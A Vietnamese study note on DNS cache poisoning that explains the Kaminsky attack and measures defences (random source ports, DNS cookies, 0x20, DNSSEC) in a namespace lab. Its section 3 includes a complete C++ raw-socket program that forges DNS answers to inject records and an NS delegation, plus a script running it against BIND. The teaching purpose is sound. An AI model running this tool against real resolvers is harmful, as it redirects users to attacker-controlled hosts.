# Giả mạo DNS (DNS spoofing)

> Đọc sau [message.md](../message/message.md) và [resolution.md](../resolution/resolution.md). Note này nói một kẻ tấn công không nhìn thấy câu hỏi của resolver vẫn đưa được câu trả lời giả vào cache ra sao, và resolver chặn việc đó bằng gì: ID và port ngẫu nhiên, DNS cookie, các quy tắc nhận dữ liệu, và DNSSEC.
>
> Điều đáng ngạc nhiên nhất: với port nguồn cố định, chỉ còn ID 16 bit ngăn câu trả lời giả. Trong lab, một máy ở xa đưa được câu trả lời giả vào cache của resolver sau 2.4 giây, với 73 lần thử. Chỉ cần đổi sang port ngẫu nhiên, như mọi resolver hiện nay, thì 300 lần thử không lần nào lọt (mục 3, mục 4).
>
> Số đo lấy trên Ubuntu 22.04, kernel 6.8, g++ 11.4, BIND 9.18.39 và dnsmasq 2.91. Các lab chạy trong network namespace và không cần root. Lệnh `tc` trong lab tự nạp module `sch_netem` nếu kernel chưa nạp. Chương trình tấn công trong note chỉ nhắm vào resolver của lab.

## 1. Ý chính cần nắm

> DNS chạy trên UDP, không có kết nối hay chữ ký nào chứng minh câu trả lời đến từ đúng server. Resolver nhận câu trả lời đầu tiên khớp với câu hỏi đang chờ: đúng địa chỉ server, đúng port, đúng ID, đúng phần question. Kẻ tấn công không thấy câu hỏi phải đoán ID và port, và phải đoán trúng trước khi câu trả lời thật về tới. Port ngẫu nhiên nhân số phải đoán lên hàng chục nghìn lần, cookie và DNSSEC chặn những câu đoán trúng.

- **Là gì**: gửi cho resolver một câu trả lời giả, mạo địa chỉ của server authoritative, để resolver cache dữ liệu giả và trả nó cho mọi client. Kiểu tấn công này gọi là đầu độc cache (cache poisoning).
- **Để làm gì, phía kẻ tấn công**: đưa người dùng tới máy do kẻ tấn công điều khiển, ví dụ trang đăng nhập giả của một ngân hàng, mà không cần chạm vào máy người dùng hay server của ngân hàng.
- **Vì sao cần hiểu**: các biện pháp chống giả mạo nằm ở resolver, firewall và cấu hình DNS. Một firewall hay NAT làm mất tính ngẫu nhiên của port là đưa resolver về tình trạng năm 2008.

## 2. Resolver nhận câu trả lời nào

Resolver chỉ nhận một câu trả lời khi mọi trường sau khớp với câu hỏi đang chờ (RFC 5452):

<div align="center">

| Trường | Kẻ tấn công biết không | Số khả năng |
|:---|:---|---:|
| Địa chỉ nguồn là server đã được hỏi | Biết, NS của zone là công khai | 1 |
| Port nguồn là 53 | Biết | 1 |
| Địa chỉ đích là resolver | Biết | 1 |
| Port đích là port nguồn của câu hỏi | Không, nếu port ngẫu nhiên | 28232 trên Linux |
| ID của thông điệp | Không | 65536 |
| Phần question giống câu hỏi | Biết, nếu chính kẻ tấn công gây ra câu hỏi | 1 |

</div>

Kẻ tấn công ở xa (off-path) không thấy gói nào giữa resolver và server. Nó chỉ gửi được gói với địa chỉ nguồn giả, nếu mạng của nó không lọc địa chỉ nguồn (BCP 38, RFC 2827). Nó cũng phải thắng một cuộc đua: câu trả lời giả phải tới trước câu trả lời thật, tức trong khoảng một RTT giữa resolver và server. Câu trả lời thật tới trước thì câu hỏi đã xong, và mọi câu trả lời giả đến sau bị bỏ.

Khi port cố định, chỉ còn 65536 ID. Gửi 1000 câu trả lời giả trong một RTT là trúng với xác suất 1000/65536, khoảng 1.5%. Khi port ngẫu nhiên trong khoảng `32768-60999` mặc định của Linux, số tổ hợp là 65536 × 28232, khoảng 1.85 tỉ, và xác suất mỗi lần còn khoảng 0.00005%.

## 3. Tấn công Kaminsky

Trước năm 2008, kẻ tấn công chỉ có một lần đua cho mỗi tên trong mỗi TTL. Thua thì câu trả lời thật nằm trong cache, phải chờ hết TTL mới đua lại. Dan Kaminsky chỉ ra cách bỏ giới hạn đó: hỏi resolver những tên chưa ai hỏi, như `x1.example.net`, `x2.example.net`. Mỗi tên mới là một câu hỏi mới tới server và một lần đua mới, không cần chờ gì. Câu trả lời giả còn kèm phần authority nói zone `example.net` do server của kẻ tấn công giữ. Resolver chấp nhận dữ liệu đó thì mọi tên trong zone đều vào tay kẻ tấn công. Năm 2008, các nhà làm DNS phối hợp phát hành bản vá cùng lúc ([CERT VU#800113](https://www.kb.cert.org/vuls/id/800113)), và bản vá chính là port nguồn ngẫu nhiên.

Lab dưới đây đặt kẻ tấn công ở `192.0.2.66` trong data center. Nó chạy server riêng cho `example.net`, trả `192.0.2.66` cho mọi tên, và chạy chương trình `spoof`. Chương trình không thấy câu hỏi nào của resolver. Với lần thử thứ `i`, nó hỏi resolver `x<i>.example.net`, rồi gửi ngay 1000 câu trả lời giả "từ" `ns1.example.net`, mỗi câu một ID ngẫu nhiên. Câu trả lời giả nói `x<i>.example.net` là `192.0.2.66`, kèm NS của `example.net` là `ns.example.net` ở `192.0.2.66`. Lab chạy ba resolver, mỗi lần khởi động mới:

- **Port nguồn cố định 5300, không cookie**: giống một resolver trước năm 2008. Kẻ tấn công biết port vì nó không đổi: chỉ cần khiến resolver hỏi một domain của mình rồi xem port nguồn.
- **Port ngẫu nhiên, không cookie**: mặc định của BIND, trừ cookie.
- **Port cố định 5300, có cookie**: cookie là mặc định của BIND.

Cả ba đều tắt QNAME minimisation, như resolver năm 2008. Lab dùng `office.sh` và `dnsnet.sh` của [dns.md](../dns.md) mục 4.

<details>
<summary>Code</summary>

```cpp
// The Kaminsky attack against the resolver of the lab, from a host that never
// sees the resolver's queries. Attempt i asks the resolver for the new name
// x<i>.example.net, so the resolver must ask ns1.example.net, then at once
// sends forged answers "from" ns1.example.net to the resolver, each with a
// random ID. A forged answer says x<i>.example.net is at EVIL, and adds that
// example.net is served by ns.example.net at EVIL. If one is accepted before
// the real answer arrives, the resolver answers x<i> with EVIL.
//   g++ -std=c++17 -O2 -Wall -Wextra spoof.cpp -o spoof
//   ./spoof RESOLVER SERVER RESOLVER_SIDE_ADDRESS PORT EVIL ATTEMPTS PER_ATTEMPT
#include <arpa/inet.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <unistd.h>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <random>
#include <string>
#include <vector>

using bytes = std::vector<uint8_t>;

static void put16(bytes& m, unsigned v) {
    m.push_back(v >> 8);
    m.push_back(v & 0xff);
}
static void put32(bytes& m, uint32_t v) {
    put16(m, v >> 16);
    put16(m, v & 0xffff);
}
static void put_addr(bytes& m, const char* a) {
    in_addr in{};
    inet_pton(AF_INET, a, &in);
    const uint8_t* p = reinterpret_cast<const uint8_t*>(&in);
    m.insert(m.end(), p, p + 4);
}

// A query, or with evil set, a forged answer with an NS for example.net and its glue.
static bytes message(unsigned id, const std::string& label, const char* evil) {
    bytes m;
    put16(m, id);
    put16(m, evil ? 0x8400 : 0x0100);                 // forged: QR, AA; query: RD
    put16(m, 1);
    put16(m, evil ? 1 : 0);
    put16(m, evil ? 1 : 0);
    put16(m, evil ? 1 : 0);
    m.push_back(label.size());
    m.insert(m.end(), label.begin(), label.end());
    size_t example = m.size();                        // offset of "example", for pointers
    const char tail[] = "\7example\3net";
    m.insert(m.end(), tail, tail + sizeof tail);      // including the root label 0
    put16(m, 1);                                      // A
    put16(m, 1);                                      // IN
    if (!evil) return m;
    put16(m, 0xc00c);                                 // answer: x<i>.example.net A EVIL
    put16(m, 1);
    put16(m, 1);
    put32(m, 300);
    put16(m, 4);
    put_addr(m, evil);
    put16(m, 0xc000 | example);                       // authority: example.net NS ns.example.net
    put16(m, 2);
    put16(m, 1);
    put32(m, 86400);
    put16(m, 5);
    size_t ns = m.size();
    m.push_back(2);
    m.push_back('n');
    m.push_back('s');
    put16(m, 0xc000 | example);
    put16(m, 0xc000 | ns);                            // additional: ns.example.net A EVIL
    put16(m, 1);
    put16(m, 1);
    put32(m, 86400);
    put16(m, 4);
    put_addr(m, evil);
    return m;
}

// The first A record in the answer section of m, or an empty string.
static std::string first_a(const uint8_t* m, ssize_t n) {
    if (n < 12) return "";
    unsigned ancount = m[6] << 8 | m[7];
    size_t p = 12;
    while (p < static_cast<size_t>(n) && m[p] != 0) p += 1 + m[p];
    p += 5;                                           // root label, QTYPE, QCLASS
    for (unsigned i = 0; i < ancount && p + 12 <= static_cast<size_t>(n); i++) {
        while (p < static_cast<size_t>(n) && m[p] != 0 && (m[p] & 0xc0) != 0xc0) p += 1 + m[p];
        p += (m[p] & 0xc0) == 0xc0 ? 2 : 1;
        unsigned type = m[p] << 8 | m[p + 1], len = m[p + 8] << 8 | m[p + 9];
        p += 10;
        if (type == 1 && len == 4 && p + 4 <= static_cast<size_t>(n)) {
            char buf[INET_ADDRSTRLEN];
            inet_ntop(AF_INET, m + p, buf, sizeof buf);
            return buf;
        }
        p += len;
    }
    return "";
}

int main(int argc, char** argv) {
    if (argc != 8) return 1;
    const char *resolver = argv[1], *server = argv[2], *target = argv[3], *evil = argv[5];
    int port = atoi(argv[4]), attempts = atoi(argv[6]), per_attempt = atoi(argv[7]);
    std::mt19937 rng(std::random_device{}());

    int ask = socket(AF_INET, SOCK_DGRAM, 0);         // our own, honest query to the resolver
    timeval wait{1, 0};
    setsockopt(ask, SOL_SOCKET, SO_RCVTIMEO, &wait, sizeof wait);
    sockaddr_in to{};
    to.sin_family = AF_INET;
    to.sin_port = htons(53);
    inet_pton(AF_INET, resolver, &to.sin_addr);
    connect(ask, reinterpret_cast<sockaddr*>(&to), sizeof to);

    int raw = socket(AF_INET, SOCK_RAW, IPPROTO_RAW); // we write the IP header ourselves
    sockaddr_in dst{};
    dst.sin_family = AF_INET;
    inet_pton(AF_INET, target, &dst.sin_addr);

    auto start = std::chrono::steady_clock::now();
    long sent = 0;
    for (int i = 1; i <= attempts; i++) {
        std::string label = "x" + std::to_string(i);
        bytes q = message(rng() & 0xffff, label, nullptr);
        send(ask, q.data(), q.size(), 0);
        for (int k = 0; k < per_attempt; k++) {
            bytes dns = message(rng() & 0xffff, label, evil);
            bytes pkt(sizeof(iphdr) + sizeof(udphdr));
            iphdr* ip = reinterpret_cast<iphdr*>(pkt.data());
            ip->version = 4;
            ip->ihl = 5;
            ip->ttl = 64;
            ip->protocol = IPPROTO_UDP;
            ip->tot_len = htons(pkt.size() + dns.size());
            inet_pton(AF_INET, server, &ip->saddr);   // pretend to be ns1.example.net
            ip->daddr = dst.sin_addr.s_addr;
            udphdr* udp = reinterpret_cast<udphdr*>(pkt.data() + sizeof(iphdr));
            udp->source = htons(53);
            udp->dest = htons(port);
            udp->len = htons(sizeof(udphdr) + dns.size());
            udp->check = 0;                           // no UDP checksum, allowed over IPv4
            pkt.insert(pkt.end(), dns.begin(), dns.end());
            sendto(raw, pkt.data(), pkt.size(), 0, reinterpret_cast<sockaddr*>(&dst), sizeof dst);
            sent++;
        }
        uint8_t buf[512];
        ssize_t n = recv(ask, buf, sizeof buf, 0);
        if (first_a(buf, n) == evil) {
            double s = std::chrono::duration<double>(std::chrono::steady_clock::now() - start).count();
            printf("   attempt %d: the resolver answers %s.example.net with %s, after %ld forged answers, %.1f s\n",
                   i, label.c_str(), evil, sent, s);
            return 0;
        }
    }
    double s = std::chrono::duration<double>(std::chrono::steady_clock::now() - start).count();
    printf("   %d attempts, %ld forged answers sent, %.1f s: none accepted\n", attempts, sent, s);
}
```

```bash
#!/bin/bash
# The network of office.sh with the DNS of dnsnet.sh, plus an attacker at
# 192.0.2.66 in the data center. It runs its own server for example.net,
# where every name is 192.0.2.66, and the spoof program, which never sees
# the queries of the ISP's resolver. Three resolvers, each freshly started:
# a fixed source port 5300 without DNS cookies, BIND's random source ports
# without cookies, and the fixed port with cookies, as BIND does by default.
# QNAME minimisation is off, as in resolvers of 2008. Needs no root:
#   unshare --user --map-root-user --net --mount bash kaminsky.sh
. ./office.sh
. ./dnsnet.sh
quiet evil
ip link add pevil netns dc type veth peer name eth0 netns evil
ip -n dc link set pevil master br0 up
ip -n evil addr add 192.0.2.66/24 dev eth0
ip -n evil link set eth0 address 02:00:00:00:03:66 up
ip -n evil route add default via 192.0.2.1
while bridge -n dc link show | grep -q 'state disabled'; do sleep 0.1; done
mkdir -p /run/dns/evil
printf '$TTL 86400\n@ SOA ns hostmaster 1 7200 3600 1209600 300\n@ NS ns\n* A 192.0.2.66\n' > /run/dns/evil/evil.zone
named_conf evil 192.0.2.66 'zone "example.net" { type primary; file "evil.zone"; };' 'recursion no;'
dns_up
named_up evil
ip netns exec isp ping -c 1 -q 192.0.2.66 > /dev/null
base=$(grep 'recursion yes;' /run/dns/isp/named.conf)
run() {                                       # run TITLE ISP_OPTIONS PORT_GUESS ATTEMPTS
    echo "== $1"
    sed -i "s/.*recursion yes;.*/$base qname-minimization disabled; $2/" /run/dns/isp/named.conf
    named_down isp
    named_up isp
    ip netns exec evil ./spoof 203.0.113.1 198.51.100.10 198.51.100.1 $3 192.0.2.66 $4 1000
    echo "   NS of example.net in the cache: $(ip netns exec laptop dig @203.0.113.1 example.net NS +norec |
        awk '$4 == "NS" { print $5 }')"
    echo "   www.example.net: $(ip netns exec laptop dig @203.0.113.1 www.example.net +short)"
    echo "   answers without the expected cookie: $(grep -c 'missing expected cookie' /run/dns/isp/log)"
}
run 'fixed port 5300, no cookies' 'send-cookie no; use-v4-udp-ports { 5300; };' 5300 3000
run 'random ports, no cookies' 'send-cookie no;' 5300 300
run 'fixed port 5300, cookies' 'use-v4-udp-ports { 5300; };' 5300 300
```

</details>

<details>
<summary>Output</summary>

```bash
g++ -std=c++17 -O2 -Wall -Wextra spoof.cpp -o spoof
unshare --user --map-root-user --net --mount bash kaminsky.sh
# -> == fixed port 5300, no cookies
# ->    attempt 73: the resolver answers x73.example.net with 192.0.2.66, after 73000 forged answers, 2.4 s
# ->    NS of example.net in the cache: ns1.example.net.
# ->    www.example.net: 198.51.100.10
# ->    answers without the expected cookie: 0
# -> == random ports, no cookies
# ->    300 attempts, 300000 forged answers sent, 6.3 s: none accepted
# ->    NS of example.net in the cache: ns1.example.net.
# ->    www.example.net: 198.51.100.10
# ->    answers without the expected cookie: 0
# -> == fixed port 5300, cookies
# ->    300 attempts, 300000 forged answers sent, 7.1 s: none accepted
# ->    NS of example.net in the cache: ns1.example.net.
# ->    www.example.net: 198.51.100.10
# ->    answers without the expected cookie: 4
```

</details>

Với port cố định và không cookie, câu trả lời giả lọt ở lần thử 73, sau 73000 gói giả và 2.4 giây. Theo tính toán ở mục 2, trung bình cần 65 lần thử. Từ lúc đó, resolver trả `192.0.2.66` cho `x73.example.net` cho mọi client, tới hết TTL 300 giây của bản ghi giả.

Phần NS giả thì không ở lại trong cache: NS của `example.net` vẫn là `ns1.example.net`, và `www.example.net` vẫn trả địa chỉ thật. BIND 9.18 trong lab giữ ủy quyền mà nó học từ zone `net`, nên lần tấn công này chỉ đầu độc được đúng tên đã đua. BIND cũng không nhận bản ghi của tên khác nằm trong câu trả lời ([resolution.md](../resolution/resolution.md) mục 6), nên kẻ tấn công không gắn thêm được `www.example.net` vào câu trả lời giả. Các quy tắc nhận dữ liệu này giới hạn thiệt hại, nhưng chúng không thay được biện pháp ở mục 4 và mục 5. Kẻ tấn công vẫn có thể đua đúng cho tên nó muốn, mỗi khi bản trong cache hết hạn.

## 4. Port nguồn ngẫu nhiên

Ca thứ hai của lab gửi 300000 câu trả lời giả trong 6.3 giây mà không câu nào được nhận. Kẻ tấn công vẫn gửi tới port 5300, còn mỗi câu hỏi của resolver ra từ một port ngẫu nhiên. Gói giả tới port không có socket nào nghe thì kernel bỏ, trước khi BIND kịp đọc ID.

Kể cả khi đoán cả port, với 1000 gói mỗi lần thử, kỳ vọng là khoảng 1.85 triệu lần thử. Với tốc độ của lab, khoảng 21 ms mỗi lần, đó là gần 11 giờ đua liên tục cho một tên. Cũng trong 11 giờ đó, resolver gửi 1.85 triệu câu hỏi cho các tên lạ, và một hệ thống giám sát bình thường đã thấy.

BIND 9.18 lấy port ngẫu nhiên trong khoảng ephemeral của hệ điều hành, trên Linux là `net.ipv4.ip_local_port_range`. Thu hẹp khoảng này là giảm số khả năng. Option `use-v4-udp-ports` mà lab dùng để cố định port đã bị đánh dấu deprecated.

> Thiết bị NAT hay firewall đứng trước resolver có thể đổi port nguồn của câu hỏi. Nếu nó đổi port theo thứ tự tăng dần, kẻ tấn công đoán được port tiếp theo, và resolver mất phần bảo vệ của mục này. Resolver nên đứng ở chỗ port nguồn ra Internet nguyên vẹn.

## 5. DNS cookie

DNS cookie (RFC 7873) là một option EDNS. Resolver gửi kèm câu hỏi một client cookie 8 byte. Server trả lại client cookie đó, kèm một server cookie mà resolver nhớ cho các lần sau. Kẻ tấn công không thấy câu hỏi nên không biết cookie. BIND 9.18 xử lý câu trả lời theo hai quy tắc:

- **Cookie sai thì coi là tấn công**: bỏ câu trả lời và tiếp tục chờ câu trả lời đúng ([resolver.c](https://gitlab.isc.org/isc-projects/bind9/-/blob/v9.18.39/lib/dns/resolver.c#L8019-L8036)).
- **Server từng gửi cookie mà câu trả lời này không có cookie** thì hỏi lại qua TCP ([resolver.c](https://gitlab.isc.org/isc-projects/bind9/-/blob/v9.18.39/lib/dns/resolver.c#L8092-L8118)). Kẻ ở xa không giả được TCP, vì phải đoán sequence number của cả cuộc bắt tay.

Ca thứ ba của lab cho thấy quy tắc thứ hai. Port vẫn cố định, nên vẫn có câu trả lời giả đoán trúng cả ID: log của resolver ghi 4 lần `missing expected cookie`. Cả 4 lần, BIND bỏ câu trả lời và hỏi lại `ns1.example.net` qua TCP, nên 300 lần thử không lần nào lọt.

Cookie chỉ bảo vệ từ câu hỏi thứ hai tới một server. Lần đầu tiên resolver chưa có server cookie, nên câu trả lời không có cookie vẫn được nhận. Server authoritative cũng phải hỗ trợ cookie, nếu không resolver không có gì để đòi.

## 6. Các lớp bảo vệ khác

<div align="center">

| Biện pháp | Chặn được gì | Giới hạn |
|:---|:---|:---|
| ID và port ngẫu nhiên (RFC 5452) | Đoán mò của kẻ ở xa | NAT đổi port làm mất tác dụng |
| DNS cookie (RFC 7873) | Câu trả lời giả tới server đã từng trao cookie | Lần hỏi đầu, server không hỗ trợ cookie |
| 0x20, viết hoa thường ngẫu nhiên tên trong câu hỏi | Thêm một bit cho mỗi chữ cái phải đoán | Tên ngắn ít chữ, một số server không giữ hoa thường |
| Quy tắc bailiwick và chỉ nhận đúng tên đang hỏi | Dữ liệu ngoài phạm vi trong câu trả lời giả | Không chặn được câu trả lời giả cho chính tên đó |
| TCP, DoT | Mọi câu trả lời giả của kẻ ở xa | Chậm hơn, server phải hỗ trợ |
| DNSSEC | Mọi dữ liệu giả, kể cả từ kẻ đứng giữa đường | Chỉ với zone đã ký và resolver có kiểm chữ ký |
| Lọc địa chỉ nguồn, BCP 38 (RFC 2827) | Gói mạo địa chỉ rời khỏi mạng của kẻ tấn công | Chỉ hiệu quả khi mọi mạng đều làm |

</div>

Chỉ DNSSEC chống được cả kẻ đứng giữa đường, như một router bị chiếm hay một Wi-Fi công cộng giả. Kẻ đó thấy câu hỏi, nên biết ID, port và cookie. Câu trả lời giả của nó vẫn hợp lệ ở mọi bước trên, chỉ trừ chữ ký: resolver kiểm chữ ký sẽ trả SERVFAIL, như ở [dnssec.md](../dnssec/dnssec.md) mục 4.

0x20 (Vixie và Dagon, 2008) dùng một bit mà DNS bỏ qua: so sánh tên không phân biệt hoa thường, nhưng server chép lại nguyên phần question. Resolver hỏi `wWw.ExAMpLe.NeT` và chỉ nhận câu trả lời chép lại đúng kiểu viết đó. Mỗi chữ cái thêm một bit ngẫu nhiên. BIND 9.18 không dùng 0x20 cho câu hỏi gửi đi, còn Google Public DNS thì có ([Google](https://developers.google.com/speed/public-dns/docs/security)).

## 7. Sai lầm thường gặp

1. **Đặt resolver sau NAT hay firewall đổi port nguồn theo thứ tự.** Port lại đoán được, và chỉ còn ID 16 bit (mục 4).
2. **Cố định port nguồn cho dễ viết rule firewall.** Đó chính là cấu hình bị tấn công trong 2.4 giây ở lab (mục 3).
3. **Chặn TCP 53 ở resolver.** Cookie dựa vào TCP để hỏi lại khi thấy câu trả lời đáng ngờ, và câu trả lời lớn cũng cần TCP (mục 5).
4. **Để resolver đệ quy mở cho cả Internet.** Kẻ tấn công cần khiến resolver hỏi tên mới, và resolver mở cho phép ai cũng làm được ([dns.md](../dns.md) mục 4).
5. **Nghĩ port ngẫu nhiên chống được mọi thứ.** Kẻ đứng giữa đường thấy cả ID lẫn port. Chỉ DNSSEC hay mã hóa đường truyền chặn được nó (mục 6).

## 8. Tóm tắt nhanh (cheat sheet)

<div align="center">

| Con số | Giá trị |
|:---|:---|
| ID của thông điệp | 16 bit, 65536 khả năng |
| Port ephemeral của Linux | `32768-60999`, 28232 khả năng |
| ID và port cùng ngẫu nhiên | Khoảng 1.85 tỉ khả năng |
| Port cố định, 1000 gói giả mỗi lần thử | Trúng 1.5% mỗi lần, trung bình 65 lần |
| Port ngẫu nhiên, 1000 gói giả mỗi lần thử | Trung bình 1.85 triệu lần |
| Client cookie, server cookie | 8 byte, 8 tới 32 byte |

</div>

<div align="center">

| Việc | Lệnh |
|:---|:---|
| Xem resolver dùng port nguồn ngẫu nhiên không | Capture câu hỏi của resolver, xem cột port nguồn |
| Xem cookie trong câu trả lời | `dig @server name`, dòng `; COOKIE:` |
| Đếm câu trả lời bị nghi giả mạo ở BIND | Log `bad cookie from`, `missing expected cookie from` |

</div>

- Kẻ ở xa phải đoán ID, port và cookie, và đoán trúng trong một RTT.
- Kẻ đứng giữa đường thì chỉ DNSSEC hay mã hóa chặn được.

## 9. Nguồn tham khảo

- A. Hubert, R. van Mook, RFC 5452, *Measures for Making DNS More Resilient against Forged Answers*, 2009. [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc5452)
- D. Eastlake 3rd, M. Andrews, RFC 7873, *Domain Name System (DNS) Cookies*, 2016. [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc7873)
- P. Ferguson, D. Senie, RFC 2827, *Network Ingress Filtering* (BCP 38), 2000. [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc2827)
- CERT/CC, *Multiple DNS implementations vulnerable to cache poisoning*, VU#800113, 2008. [kb.cert.org](https://www.kb.cert.org/vuls/id/800113)
- P. Vixie, D. Dagon, *Use of Bit 0x20 in DNS Labels to Improve Transaction Identity*, Internet-Draft, 2008. [datatracker.ietf.org](https://datatracker.ietf.org/doc/html/draft-vixie-dnsext-dns0x20-00)
- Google, *Google Public DNS: Security Benefits*. [developers.google.com](https://developers.google.com/speed/public-dns/docs/security)
- ISC, *BIND 9.18 Administrator Reference Manual*: [`send-cookie`](https://bind9.readthedocs.io/en/v9.18.39/reference.html#namedconf-statement-send-cookie), [`use-v4-udp-ports`](https://bind9.readthedocs.io/en/v9.18.39/reference.html#namedconf-statement-use-v4-udp-ports).
- BIND 9.18.39: [`lib/dns/resolver.c`](https://gitlab.isc.org/isc-projects/bind9/-/blob/v9.18.39/lib/dns/resolver.c).
- Man page [raw(7)](https://man7.org/linux/man-pages/man7/raw.7.html), [ip(7)](https://man7.org/linux/man-pages/man7/ip.7.html).
